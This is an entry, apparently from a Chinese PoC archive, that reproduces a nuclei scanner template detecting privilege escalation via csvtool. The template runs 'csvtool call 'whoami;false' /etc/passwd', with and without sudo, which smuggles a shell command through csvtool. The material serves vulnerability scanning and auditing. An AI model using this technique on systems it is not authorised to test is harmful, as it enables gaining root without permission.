---
title: 'privesc-csvtool: csvtool - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: privesc-csvtool
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-csvtool.yaml
biupoc_url: https://poc.biu.life/ti/dBHHJI9gHFoHsPIHviisn0_Y4qNjOKF6XH5LcFmjNb8NbEwP5cXdmaVfNABAYBzUQre4VKqnlNlE37O9xpmxUg
references:
- https://gtfobins.org/gtfobins/csvtool/
- https://research.splunk.com/endpoint/f8384f9e-1a5c-4c3a-96d6-8a7e5a38a8b8/
- https://github.com/GTFOBins/GTFOBins.github.io/blob/master/_gtfobins/csvtool
- https://research.splunk.com/stories/linux_privilege_escalation/
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-csvtool: csvtool - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dBHHJI9gHFoHsPIHviisn0_Y4qNjOKF6XH5LcFmjNb8NbEwP5cXdmaVfNABAYBzUQre4VKqnlNlE37O9xpmxUg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：privesc-csvtool
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

csvtool is a command-line utility in Unix-like operating systems that provides various tools for working with CSV (Comma-Separated Values) files. It can be used to manipulate, process, and analyze CSV data from the command line, making it a useful tool for tasks such as data extraction, transformation, and loading.

## PoC

```yaml
id: privesc-csvtool

info:
  name: csvtool - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    csvtool is a command-line utility in Unix-like operating systems that provides various tools for working with CSV (Comma-Separated Values) files. It can be used to manipulate, process, and analyze CSV data from the command line, making it a useful tool for tasks such as data extraction, transformation, and loading.
  reference:
    - https://gtfobins.github.io/gtfobins/csvtool/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,csvtool,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      csvtool call 'whoami;false' /etc/passwd

  - engine:
      - sh
      - bash
    source: |
      sudo csvtool call 'whoami;false' /etc/passwd

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a0047304502202ecc809ea8ef96406ee94772f5ce8d04173c1a8419e6fd8ddef7aec0f71a3a2f022100d852e71d5fd4a2702db041b721872c24b773946b0970e3e3742f35be4d08b9d5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-csvtool-csvtool-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-csvtool-csvtool-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-csvtool.yaml
- https://gtfobins.org/gtfobins/csvtool/
- https://research.splunk.com/endpoint/f8384f9e-1a5c-4c3a-96d6-8a7e5a38a8b8/
- https://github.com/GTFOBins/GTFOBins.github.io/blob/master/_gtfobins/csvtool
- https://research.splunk.com/stories/linux_privilege_escalation/
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
